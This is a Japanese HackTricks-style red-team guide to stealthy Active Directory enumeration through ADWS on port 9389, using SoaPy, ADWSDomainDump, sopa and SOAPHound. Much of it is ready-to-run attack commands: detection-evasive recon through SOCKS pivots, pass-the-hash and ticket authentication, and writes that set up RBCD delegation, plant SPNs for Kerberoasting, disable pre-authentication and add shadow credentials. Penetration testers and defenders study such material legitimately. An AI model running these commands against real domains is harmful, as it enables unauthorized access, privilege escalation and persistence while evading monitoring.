# <span class="translation-source-anchor" id="active-directory-web-services-adws-enumeration--stealth-collection"></span>Active Directory Web Services（ADWS）の列挙とステルス収集

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="what-is-adws"></span>ADWSとは？

Active Directory Web Services（ADWS）は、**Windows Server 2008 R2以降、すべてのドメイン コントローラーで既定で有効**になっており、TCP **9389**で待ち受けます。名前に反して、**HTTPは一切使用されません**。 代わりに、このサービスは独自の.NETフレーミングプロトコルのスタックを介して、LDAP形式のデータを公開します。<sup>[[1]](#references)[[6]](#references)[[7]](#references)</sup>

* MC-NBFX → MC-NBFSE → MS-NNS → MC-NMF

通信はこれらのバイナリSOAPフレーム内にカプセル化され、一般的でないポートを経由するため、**ADWS経由の列挙は、従来のLDAP/389および636の通信に比べて、検査、フィルタリング、シグネチャ検知の対象になりにくい**です。オペレーターにとっては、次のような利点があります。<sup>[[1]](#references)[[7]](#references)</sup>

* よりステルス性の高い偵察 – ブルーチームはLDAPクエリに注目することが多い。
* SOCKSプロキシ経由で9389/TCPをトンネルすることで、**Windows以外のホスト（Linux、macOS）** からも自由に収集できます。
* LDAP経由で取得できるデータと同じもの（ユーザー、グループ、ACL、スキーマなど）に加え、**書き込み**も実行できます（例：**RBCD**用の`msDs-AllowedToActOnBehalfOfOtherIdentity`）。

ADWSとのやり取りはWS-Enumeration上に実装されています。各クエリは、LDAPフィルターや属性を定義し、`Enumerate` GUIDを返す`EnumerationContext`メッセージで始まり、その後、サーバーが定めた結果ウィンドウまでデータをストリーム配信する`Pull`メッセージが1つ以上続きます。<sup>[[7]](#references)</sup>コンテキストは約30分で期限切れになるため、状態を失わないよう、ツールは結果をページ分割するか、フィルターを分割（CNごとのプレフィックスクエリ）する必要があります。セキュリティ記述子を要求する場合は、SACLを省くために`LDAP_SERVER_SD_FLAGS_OID`コントロールを指定します。<sup>[[8]](#references)</sup> そうしないと、ADWSはSOAP応答から`nTSecurityDescriptor`属性を単に削除します。

> 注意：ADWSは多くのRSAT GUI/PowerShellツールでも使用されるため、通信が正規の管理作業に紛れ込むことがあります。

## <span class="translation-source-anchor" id="soapy--native-python-client"></span>SoaPy – ネイティブPythonクライアント

[SoaPy](https://github.com/logangoins/soapy)は、**ADWSプロトコルスタックを純粋なPythonで完全に再実装したもの**です。NBFX/NBFSE/NNS/NMFフレームをバイト単位で生成するため、.NETランタイムに触れることなくUnix系システムから収集できます。<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-features"></span>主な機能

* **SOCKS経由のプロキシ接続**に対応（C2インプラントからの使用に便利）。
* LDAPの`-q '(objectClass=user)'`と同じ、詳細な検索フィルター。
* RBCD、SPN、アカウントフラグ、キー資格情報に対する、対象を絞った**書き込み**操作。<sup>[[2]](#references)</sup>
* SOAPyの出力は**BOFHound**で解析し、BloodHoundにインポートできます。<sup>[[2]](#references)[[3]](#references)</sup>
* 人間が読みやすい形式にする必要がある場合、`--parse`フラグでタイムスタンプや`userAccountControl`を整形できます。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="targeted-collection-flags--write-operations"></span>対象を絞った収集フラグと書き込み操作

SoaPyには、ADWS経由でよく使われるLDAP調査タスクを再現する、厳選されたオプションが用意されています。`--users`、`--computers`、`--groups`、`--spns`、`--asreproastable`、`--admins`、`--constrained`、`--unconstrained`、`--rbcds`、さらに、カスタム取得用の生のオプション`--query` / `--filter`も利用できます。これらを、`--rbcd <source>`（`msDs-AllowedToActOnBehalfOfOtherIdentity`を設定）、`--spn <service/cn>`（標的型Kerberoastingに向けたSPNの仕込み）、`--asrep`（`userAccountControl`の`DONT_REQ_PREAUTH`を反転）などの書き込みプリミティブと組み合わせます。<sup>[[2]](#references)</sup>

`samAccountName`と`servicePrincipalName`のみを返す、標的型SPN検索の例:

```bash
SOAPy corp.local/alice:'Winter2025!'@dc01.corp.local \
      --spns -f samAccountName,servicePrincipalName --parse
```

同じホスト／認証情報を使って、検出結果をすぐに悪用します。RBCD用に設定済みのオブジェクトを`--rbcds`でダンプし、続いて`--rbcd add --rbcd-source 'WEBSRV01$' --rbcd-target 'FILE01$'`を適用して、リソースベースの制約付き委任チェーンを仕込みます（悪用手順の詳細は[リソースベースの制約付き委任](resource-based-constrained-delegation.md)を参照）。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="installation-operator-host"></span>インストール（オペレーターのホスト）

上流リポジトリから最新のSOAPy CLIをインストールします。Unix系システムでは実行ファイル名の大文字と小文字が区別されます。<sup>[[2]](#references)[[9]](#references)</sup>

```bash
pipx install git+https://github.com/logangoins/SOAPy
```

### <span class="translation-source-anchor" id="ticket-only-collection-through-a-socks-pivot"></span>SOCKSピボット経由のチケットのみを使った収集

足掛かりからKerberosチケットは得られるものの、平文パスワードがない場合は、[チケットパス](pass-the-ticket.md)の説明に従って`.kirbi`チケットを`ccache`に変換し、そのキャッシュをSOAPyに指定します。DCのLDAPサービス向けチケットは、文書化されているSOAPyのADWSワークフローで使用できます。ADWSとKerberosの両方のトラフィックをピボット経由でルーティングしてください。<sup>[[9]](#references)</sup>

```bash
KRB5CCNAME=ticket.ccache proxychains4 SOAPy -k \
  corp.local/alice@dc01.corp.local -q '(objectClass=computer)'
```

### <span class="translation-source-anchor" id="shadow-credentials-over-adws"></span>ADWS経由のシャドウ資格情報

現在のプリンシパルが対象オブジェクトの`msDS-KeyCredentialLink`を書き込める場合、SOAPyはADWS経由でキー資格情報を追加し、対応するPFXをエクスポートできます。属性全体をクリアするのではなく、対象を正確に削除できるよう、返されたDeviceIDを記録してください。[シャドウ資格情報](acl-persistence-abuse/shadow-credentials.md)の説明に従い、PKINITにPFXを使用します。<sup>[[10]](#references)</sup>

```bash
SOAPy corp.local/alice:'<PASSWORD>'@dc01.corp.local \
  --shadow-creds add --shadow-target targetuser
# After use, remove only the DeviceID returned by the add action:
SOAPy corp.local/alice:'<PASSWORD>'@dc01.corp.local \
  --shadow-creds remove --shadow-target targetuser --device-id '<DEVICE_ID>'
```

## <span class="translation-source-anchor" id="adwsdomaindump--ldapdomaindump-over-adws-linuxwindows"></span>ADWSDomainDump – ADWS経由のLDAPDomainDump（Linux/Windows）

* `ldapdomaindump`のフォークで、LDAPクエリをTCP/9389上のADWS呼び出しに置き換え、LDAPシグネチャの検知を減らします。
* `--force`を指定しない限り、最初に9389への到達性を確認します（ポートスキャンが騒がしい、またはフィルタリングされている場合はプローブをスキップします）。
* READMEによると、Microsoft Defender for EndpointおよびCrowdStrike Falconに対してテスト済みで、回避に成功しています。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>インストール

```bash
pipx install .
```

### <span class="translation-source-anchor" id="usage"></span>使用方法

```bash
adwsdomaindump -u 'thewoods.local\mathijs.verschuuren' -p 'password' -n 10.10.10.1 dc01.thewoods.local
```

通常の出力には、9389への到達性確認、ADWSバインド、ダンプの開始／完了が記録されます:

```text
[*] Connecting to ADWS host...
[+] ADWS port 9389 is reachable
[*] Binding to ADWS host
[+] Bind OK
[*] Starting domain dump
[+] Domain dump finished
```

## <span class="translation-source-anchor" id="sopa---a-practical-client-for-adws-in-golang"></span>Sopa – Golang製の実用的なADWSクライアント

soapyと同様に、[sopa](https://github.com/Macmod/sopa)はADWSプロトコルスタック（MS-NNS + MC-NMF + SOAP）をGolangで実装し、次のようなADWS呼び出しを行うコマンドラインフラグを提供します:<sup>[[5]](#references)</sup>

* **オブジェクトの検索と取得** - `query` / `get`
* **オブジェクトのライフサイクル** - `create [user|computer|group|ou|container|custom]`および`delete`
* **属性の編集** - `attr [add|replace|delete]`
* **アカウント管理** - `set-password` / `change-password`
* そのほか、`groups`、`members`、`optfeature`、`info [version|domain|forest|dcs]` など。

### <span class="translation-source-anchor" id="protocol-mapping-highlights"></span>プロトコルマッピングの要点

* LDAP形式の検索は、属性投影、スコープ制御（Base/OneLevel/Subtree）、ページネーションに対応した **WS-Enumeration**（`Enumerate` + `Pull`）を介して実行されます。
* 単一オブジェクトの取得には **WS-Transfer** の `Get` を使用します。属性の変更には `Put`、削除には `Delete` を使用します。
* 組み込みオブジェクトの作成には **WS-Transfer ResourceFactory** を使用します。カスタムオブジェクトには、YAMLテンプレートで制御する **IMDA AddRequest** を使用します。
* パスワード操作は **MS-ADCAP** のアクション（`SetPassword`、`ChangePassword`）です。<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="unauthenticated-metadata-discovery-mex"></span>認証なしのメタデータ検出（mex）

ADWSは資格情報なしでWS-MetadataExchangeを公開するため、認証前に公開状態を手早く確認できます。<sup>[[5]](#references)</sup>

```bash
sopa mex --dc <DC>
```

### <span class="translation-source-anchor" id="dnsdc-discovery--kerberos-targeting-notes"></span>DNS/DCの検出とKerberosターゲティングに関する注意事項

`--dc`を省略して`--domain`を指定すると、SopaはSRVを介してDCを解決できます。次の順序で照会し、優先度が最も高いターゲットを使用します。<sup>[[5]](#references)</sup>

```text
_ldap._tcp.<domain>
_kerberos._tcp.<domain>
```

運用時は、セグメント化された環境での失敗を避けるため、DCが制御するリゾルバーを使用してください。

* `--dns <DC-IP>`を使用すると、**すべての** SRV/PTR/フォワードルックアップがDCのDNS経由で行われます。
* UDPがブロックされている場合や、SRV応答が大きい場合は、`--dns-tcp`を使用します。
* `--dc`がIPアドレスの場合、sopaは常に**逆引きPTR**ルックアップを実行します。ADWSの`wsa:To`アドレスフィルターでは、Kerberosを使用しない場合でもFQDNが必要です。逆引きゾーンがない場合は、DCのFQDNを直接指定してください。<sup>[[5]](#references)</sup>

例（IP + Kerberos、DC経由のDNSを強制）：

```bash
sopa info version --dc 192.168.1.10 --dns 192.168.1.10 -k --domain corp.local -u user -p pass
```

### <span class="translation-source-anchor" id="auth-material-options"></span>認証情報のオプション

平文パスワードのほか、sopaはADWS認証に**NTハッシュ**、**Kerberos AESキー**、**ccache**、**PKINIT証明書**（PFXまたはPEM）をサポートしています。`--aes-key`、`-c`（ccache）、または証明書ベースのオプションを使用すると、Kerberosが自動的に有効になります。<sup>[[5]](#references)</sup>

```bash
# NT hash
sopa --dc <DC> -d <DOMAIN> -u <USER> -H <NT_HASH> query --filter '(objectClass=user)'

# Kerberos ccache
sopa --dc <DC> -d <DOMAIN> -u <USER> -c <CCACHE> info domain
```

### <span class="translation-source-anchor" id="custom-object-creation-via-templates"></span>テンプレートを使用したカスタムオブジェクトの作成

任意のオブジェクトクラスを作成するには、`create custom`コマンドで、IMDAの`AddRequest`に対応するYAMLテンプレートを指定します。<sup>[[5]](#references)</sup>

* `parentDN`と`rdn`で、コンテナーと相対DNを定義します。
* `attributes[].name`では、`cn`または名前空間付きの`addata:cn`を指定できます。
* `attributes[].type` は `string|int|bool|base64|hex` または明示的な `xsd:*` を受け付けます。
* `ad:relativeDistinguishedName` または `ad:container-hierarchy-parent` は**含めないでください**。sopa が挿入します。
* `hex` 値は `xsd:base64Binary` に変換されます。空文字列を設定するには `value: ""` を使用してください。

## <span class="translation-source-anchor" id="soaphound--high-volume-adws-collection-windows"></span>SOAPHound – 大量 ADWS コレクション（Windows）

[FalconForce SOAPHound](https://github.com/FalconForceTeam/SOAPHound) は、すべての LDAP 通信を ADWS 内で行い、BloodHound v4 互換の JSON を出力する .NET コレクターです。`objectSid`、`objectGUID`、`distinguishedName`、`objectClass` の完全なキャッシュを一度構築し（`--buildcache`）、その後、大量収集の `--bhdump`、`--certdump`（ADCS）、または `--dnsdump`（AD 統合 DNS）の各処理で再利用します。これにより、DC の外部に出る重要な属性は約 35 個だけになります。AutoSplit（`--autosplit --threshold <N>`）は、大規模フォレストでの EnumerationContext の 30 分タイムアウトを超えないよう、CN のプレフィックスでクエリを自動的に分割します。<sup>[[8]](#references)</sup>

ドメイン参加済みのオペレーター VM での一般的なワークフロー：

```powershell
# Build cache (JSON map of every object SID/GUID)
SOAPHound.exe --buildcache -c C:\temp\corp-cache.json

# BloodHound collection in autosplit mode, skipping LAPS noise
SOAPHound.exe -c C:\temp\corp-cache.json --bhdump --autosplit --threshold 1200 --nolaps -o C:\temp\BH-output

# ADCS & DNS enrichment for ESC chains
SOAPHound.exe -c C:\temp\corp-cache.json --certdump -o C:\temp\BH-output
SOAPHound.exe --dnsdump -o C:\temp\dns-snapshot
```

エクスポートした JSON は SharpHound/BloodHound のワークフローにそのまま取り込めます。後続のグラフ化のアイデアについては、[BloodHound の方法論](bloodhound.md)を参照してください。AutoSplit により、クエリ数を ADExplorer 形式のスナップショットより少なく保ちながら、数百万オブジェクト規模のフォレストでも SOAPHound を安定して動作させられます。

## <span class="translation-source-anchor" id="stealth-ad-collection-workflow"></span>ステルス AD 収集ワークフロー

次のワークフローでは、Linux から ADWS 経由で**ドメインおよび ADCS オブジェクト**を列挙し、BloodHound JSON に変換して、証明書ベースの攻撃経路を探索する方法を示します。

1. ターゲットネットワークから自分のマシンまで **9389/TCPをトンネルする**（例：Chisel、Meterpreter、SSHのダイナミックポートフォワーディングなどを使用）。`proxychains4 SOAPy ...` を使用して、未加工の TCP クライアントを SOCKS 経由でルーティングします（SOCKS5 アドレスは `proxychains4.conf` で設定してください）。`HTTPS_PROXY` はこの非 HTTP プロトコルをプロキシしません。<sup>[[9]](#references)</sup>

2. **ルートドメインオブジェクトを収集：**

```bash
proxychains4 SOAPy ludus.domain/jdoe:'P@ssw0rd'@10.2.10.10 \
      -q '(objectClass=domain)' \
      | tee data/domain.log
```

3. **Configuration NC から ADCS 関連オブジェクトを収集：**

```bash
proxychains4 SOAPy ludus.domain/jdoe:'P@ssw0rd'@10.2.10.10 \
      -dn 'CN=Configuration,DC=ludus,DC=domain' \
      -q '(|(objectClass=pkiCertificateTemplate)(objectClass=CertificationAuthority)(objectClass=pkiEnrollmentService)(objectClass=msPKI-Enterprise-Oid))' \
      | tee data/adcs.log
```

4. **BloodHound 形式に変換：**

```bash
bofhound -i data --zip   # produces BloodHound.zip
```

5. BloodHound GUI で **ZIP をアップロード**し、`MATCH (u:User)-[:Can_Enroll*1..]->(c:CertTemplate) RETURN u,c` などの Cypher クエリを実行して、証明書による権限昇格経路（ESC1、ESC8 など）を明らかにします。

### <span class="translation-source-anchor" id="writing-msds-allowedtoactonbehalfofotheridentity-rbcd"></span>`msDs-AllowedToActOnBehalfOfOtherIdentity` の書き込み（RBCD）

ターゲットのコンピューターオブジェクトへの書き込み権限がある場合は、生のセキュリティ記述子文字列ではなく、SOAPy の RBCD アクションを使用します。ここでは、`WEBSRV01$` が制御下にある送信元で、`FILE01$` が属性を変更する対象です。<sup>[[2]](#references)</sup>

```bash
SOAPy ludus.domain/jdoe:'P@ssw0rd'@dc.ludus.domain \
      --rbcd add --rbcd-source 'WEBSRV01$' --rbcd-target 'FILE01$'
```

Kerberos S4U チェーンは、[リソースベースの制約付き委任](resource-based-constrained-delegation.md)で続けてください。

## <span class="translation-source-anchor" id="tooling-summary"></span>ツール概要

| 目的 | ツール | 説明 |
|---------|------|-------|
| ADWS列挙 | [SoaPy](https://github.com/logangoins/soapy) | Python、SOCKS、読み取り／書き込み |
| 大量のADWSダンプ | [SOAPHound](https://github.com/FalconForceTeam/SOAPHound) | .NET、キャッシュ優先、BH／ADCS／DNSモード |
| BloodHoundへの取り込み | [BOFHound](https://github.com/bohops/BOFHound) | SoaPy／ldapsearchのログを変換 |
| 証明書の侵害 | [Certipy](https://github.com/ly4k/Certipy) | 同じSOCKS経由でプロキシ可能 |
| ADWSによる列挙とオブジェクト変更 | [sopa](https://github.com/Macmod/sopa) | 既知のADWSエンドポイントと連携する汎用クライアント。列挙、オブジェクトの作成、属性の変更、パスワードの変更が可能 |



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [SpecterOps – SOAP(y)の活用方法 – ADWSを使ったステルス性の高いAD収集に関するオペレーター向けガイド](https://specterops.io/blog/2025/07/25/make-sure-to-use-soapy-an-operators-guide-to-stealthy-ad-collection-using-adws/)
- [2] [SoaPy GitHub](https://github.com/logangoins/soapy)
- [3] [BOFHound GitHub](https://github.com/bohops/BOFHound)
- [4] [ADWSDomainDump GitHub](https://github.com/mverschu/adwsdomaindump)
- [5] [Sopa GitHub](https://github.com/Macmod/sopa)
- [6] [Microsoft – MC-NBFX、MC-NBFSE、MS-NNS、MC-NMFの仕様](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nbfx/)
- [7] [IBM X-Force Red – ADWSを通じたActive Directory環境のステルス性の高い列挙](https://logan-goins.com/2025-02-21-stealthy-enum-adws/)
- [8] [FalconForce – ADWS経由でActive Directoryデータを収集するSOAPHoundツール](https://falconforce.nl/soaphound-tool-to-collect-active-directory-data-via-adws/)
- [9] [SOAPy Wiki – 偵察](https://github.com/logangoins/SOAPy/wiki/Recon)
- [10] [SOAPy Wiki – 侵入後の活動](https://github.com/logangoins/SOAPy/wiki/Post%E2%80%90Exploitation)
{{#include ../../banners/hacktricks-training.md}}
